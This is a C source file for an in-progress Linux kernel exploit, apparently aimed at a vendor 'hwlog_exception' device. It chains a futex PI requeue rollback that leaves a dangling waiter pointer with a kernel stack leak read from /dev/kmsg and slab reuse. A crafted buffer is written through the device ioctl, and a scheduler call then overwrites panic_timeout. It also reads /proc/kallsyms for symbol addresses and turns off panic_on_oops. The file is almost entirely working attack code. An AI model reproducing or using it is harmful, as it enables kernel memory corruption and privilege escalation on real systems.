/* Stack-based A, third design -- the one that matches the working selfmutex.
 *
 * Facts learned:
 *   - sched_setattr() can only target ourselves without CAP_SYS_NICE, so the
 *     walked task must call it itself
 *   - the walk dereferences A = waiter->lock taken from OUR pi_blocked_on, so the
 *     carrier buffer must live on OUR OWN kernel stack
 *   - therefore A = own_stack + 0x3870, and we must know own_stack
 *
 * How to learn own_stack without dying: slab reuse.  Fork C1, make it fault so
 * the kernel prints its stack s1; C1 dies and its stack object returns to the
 * thread_stack cache; the next fork very likely gets the same object.
 * So C2 assumes its stack == s1 and uses A = s1 + 0x3870.
 *
 * Everything (blocking, rollback, carrier, sched_setattr) happens on C2's MAIN
 * thread, exactly like the working selfmutex, except A is a stack address.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

#define SHM_INNER   0
#define SHM_PARK    4
#define SHM_TARGET  8
#define SHM_S1      64
#define SHM_READY   72
#define SHM_BUF     128
#define SHM_LEN     1288

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long a, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &a, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = a; break; }
    }
    fclose(f);
    return found;
}

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static long read_panic(void)
{
    char b[64] = {0};
    int fd = open("/proc/sys/kernel/panic", O_RDONLY);
    if (fd < 0) return -1;
    read(fd, b, sizeof b - 1);
    close(fd);
    return strtol(b, NULL, 10);
}

/* helper thread in C2: owns `target`, then blocks taking `inner`
 * (inner is already held by C2's main thread -> this is the deadlock the
 * rollback path needs).  The two addresses are passed separately because they
 * are not adjacent in the shared page. */
struct owner_args { uint32_t *target; uint32_t *inner; };

static void *owner_thread(void *p)
{
    struct owner_args *a = (struct owner_args *)p;
    *a->target = 0;
    futex6(a->target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);     /* owns target */
    usleep(20000);
    futex6(a->inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);      /* wants inner -> blocks */
    return NULL;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); }

    unsigned long long init_task = ksym("init_task");
    unsigned long long pt = ksym("panic_timeout");
    printf("[v3] init_task=%#llx panic_timeout=%#llx\n", init_task, pt);
    printf("[v3] panic(before)=%ld\n", read_panic());
    fflush(stdout);

    unsigned char *shm = mmap(NULL, 4096, PROT_READ|PROT_WRITE,
                              MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    uint32_t *u32 = (uint32_t *)shm;

    /* 1. leak a child's stack; slab reuse will give it to C2 */
    pid_t c1 = fork();
    if (c1 == 0) { volatile int *p = (volatile int *)0x12345000; *p = 1; _exit(0); }
    uint64_t s1 = 0;
    for (int i = 0; i < 200 && !s1; i++) { s1 = read_stack_leak(100); if (!s1) usleep(20000); }
    int st; waitpid(c1, &st, 0);
    printf("[v3] leaked stack = %#llx\n", (unsigned long long)s1);
    if (!s1) return 1;
    fflush(stdout);
    *(uint64_t *)(shm + SHM_S1) = s1;

    /* 2. C2: everything on its main thread */
    pid_t c2 = fork();
    if (c2 == 0) {
        uint64_t sv = *(uint64_t *)(shm + SHM_S1);
        uint64_t A = sv + BUF_BASE_OFF;
        uint64_t x27 = pt - 0x18;

        /* carrier buffer lives in shared memory here, but the ioctl copies it to
         * the stack at a fixed offset, so the CONTENT is what matters */
        unsigned char *buf = shm + SHM_BUF;
        memset(buf, 0, SHM_LEN);
        *(uint64_t *)(buf + 0x10) = x27;
        *(uint64_t *)(buf + 0x18) = init_task;
        *(uint64_t *)(buf + WAITER_OFF + 0x38) = A;
        *(uint32_t *)(buf + WAITER_OFF + 0x40) = 139;

        FILE *f = fopen("/proc/misc", "r");
        int minor = -1;
        if (f) { char l[256]; while (fgets(l, sizeof l, f))
                 if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
        if (minor < 0) _exit(6);
        mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
        int fd = open("/tmp/hwlog_exc", O_RDWR);
        if (fd < 0) _exit(7);

        /* main thread of C2 locks inner, then waits on park with REQUEUE_PI */
        u32[0] = 0;
        futex6(u32, FUTEX_LOCK_PI, 0, NULL, NULL, 0);       /* C2 owns inner */
        printf("[v3] C2 owns inner, A=%#llx, now waiting on park\n",
               (unsigned long long)A); fflush(stdout);

        /* helper owns target then blocks on inner -> C2 waits -> deadlock */
        struct owner_args oa = { u32 + 2, u32 };
        pthread_t h;
        pthread_create(&h, NULL, owner_thread, &oa);

        /* tell the parent we are about to wait, give it time to arm the requeue */
        *(volatile int *)(shm + SHM_READY) = 1;
        __sync_synchronize();
        usleep(150000);

        struct timespec ts;
        clock_gettime(CLOCK_REALTIME, &ts);
        ts.tv_sec += 3;
        long r = futex6(u32 + 1, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME,
                        0, &ts, u32 + 2, 0);
        printf("[v3] C2 park wait -> %ld errno=%d (%s)\n", r, errno, strerror(errno));
        fflush(stdout);

        /* rollback happened: C2's pi_blocked_on dangles.  Write the carrier. */
        ioctl(fd, EREC_WRITE_EVENT, buf);
        printf("[v3] C2 carrier written, calling sched_setattr on self\n"); fflush(stdout);

        struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
                 uint64_t rt, dl, per; } a;
        memset(&a, 0, sizeof a);
        a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
        syscall(__NR_sched_setattr, 0, &a, 0);
        printf("[v3] C2 survived sched_setattr\n"); fflush(stdout);
        for (;;) pause();
    }

    /* parent: drive the requeue that causes the -EDEADLK rollback in C2 */
    for (int i = 0; i < 300; i++) {
        if (*(volatile int *)(shm + SHM_READY)) break;
        usleep(10000);
    }
    usleep(200000);
    /* val  = number to wake (1), val2 = requeue count (1),
     * val3 = expected value of *uaddr1 == *park, which C2 has not changed (0) */
    long r = futex6(u32 + 1, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, u32 + 2, 0);
    printf("[v3] parent CMP_REQUEUE_PI -> %ld errno=%d (%s)\n", r, errno, strerror(errno));
    fflush(stdout);
    /* C2 must: return from the futex call, write the carrier, call
     * sched_setattr and then either crash (walk ran) or survive.  Wait for it
     * rather than killing it early -- an early SIGKILL was masking whether the
     * walk ever executed. */
    int died = 0;
    for (int i = 0; i < 100; i++) {
        int s2 = 0;
        if (waitpid(c2, &s2, WNOHANG) == c2) { died = 1; st = s2; break; }
        usleep(100000);
    }
    printf("[v3] child %s", died ? "exited" : "still alive after 10s\n");
    if (died) printf(" status=%#x signal=%d\n", st, WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    printf("[v3] panic(after)=%ld expected=%#lx\n",
           read_panic(), (unsigned long)(pt & 0xffffffffu));
    if (!died) kill(c2, SIGKILL);
    waitpid(c2, &st, 0);
    printf("[v3] done\n");
    return 0;
}
